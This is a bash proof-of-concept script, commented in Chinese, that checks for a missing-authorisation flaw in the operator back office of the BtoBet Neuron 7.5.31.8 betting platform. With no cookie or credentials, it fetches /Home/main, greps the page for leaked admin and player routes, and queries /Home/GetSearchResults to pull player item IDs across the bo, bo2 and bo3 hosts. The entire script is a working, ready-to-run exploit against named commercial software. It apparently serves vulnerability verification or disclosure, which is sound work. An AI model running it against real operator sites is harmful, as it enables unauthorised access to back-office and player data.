#!/usr/bin/env bash
# BtoBet Neuron 7.5.31.8 运营商后台 (bo/bo2/bo3) 缺失 [Authorize] 验证脚本
# 用法: H=bo.example.com bash btobet_bo_unauth_home_main_and_search.sh
set -u
H="${H:-bo.example.com}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
CURL="curl -sk --noproxy * -A $UA"

echo "[*] target = https://$H  (全程不带 Cookie / Authorization)"

echo "[1] 阴性对照: 随机路径 -> 期望 302 /Error/NotFound"
curl -sk --noproxy '*' -A "$UA" -o /dev/null \
     -w '    -> %{http_code} %{size_download} %{redirect_url}\n' \
     "https://$H/zzq-random-9f3a"

echo "[2] 主判据: /Home/main -> 期望 200 + 133361B + <title>Main</title> + 无 Set-Cookie"
curl -sk --noproxy '*' -A "$UA" -D hdr.txt -o main.html \
     -w '    -> %{http_code} %{size_download}\n' "https://$H/Home/main"
grep -o '<title>[^<]*</title>' main.html | head -1
echo -n "    Set-Cookie 条数(期望0): "; grep -ci '^set-cookie' hdr.txt

echo "    泄露路由样本:"
grep -oE '/(PlayerList|PlayerProfile|Admin/AdminDetails|Role/RolePermissions|UserLogs/GetUserLogs|Player/Transactions|PaymentProfiles/DeletePaymentProfile|DashboardSettings/DeleteDashboard)[^"'"'"' ]*' main.html | sort -u | head -20

echo "[3] 数据面: /Home/GetSearchResults?text=<ID前缀> -> 期望 200 + ItemId 数组"
for t in 1 2 9; do
  echo -n "    text=$t : "
  curl -sk --noproxy '*' -A "$UA" "https://$H/Home/GetSearchResults?text=$t" | head -c 240; echo
done

echo "[4] 阳性对照: 其它动作端点 -> 期望 302 /Home/UnAuthenticateResponse"
for p in "/UserLogs/GetUserLogs" "/PlayerProfile?id=1" "/Admin/AdminDetails" "/Role/RolePermissions?id=1" "/Player/Transactions"; do
  curl -sk --noproxy '*' -A "$UA" -o /dev/null \
       -w "    $p -> %{http_code} %{redirect_url}\n" "https://$H$p"
done

echo "[*] 判定: [1]302/Error/NotFound 且 [2]200+Main+无Cookie 且 [3]出 ItemId 且 [4]全 302 UnAuthenticateResponse"
echo "    => HomeController 漏挂 [Authorize]（全站鉴权体系存在，缺的是局部）"

echo "[*] 复现 bo2/bo3: H=bo2.<domain> / H=bo3.<domain> 重跑 [1][2]，三条同为 200/133361 即同一镜像同一缺口"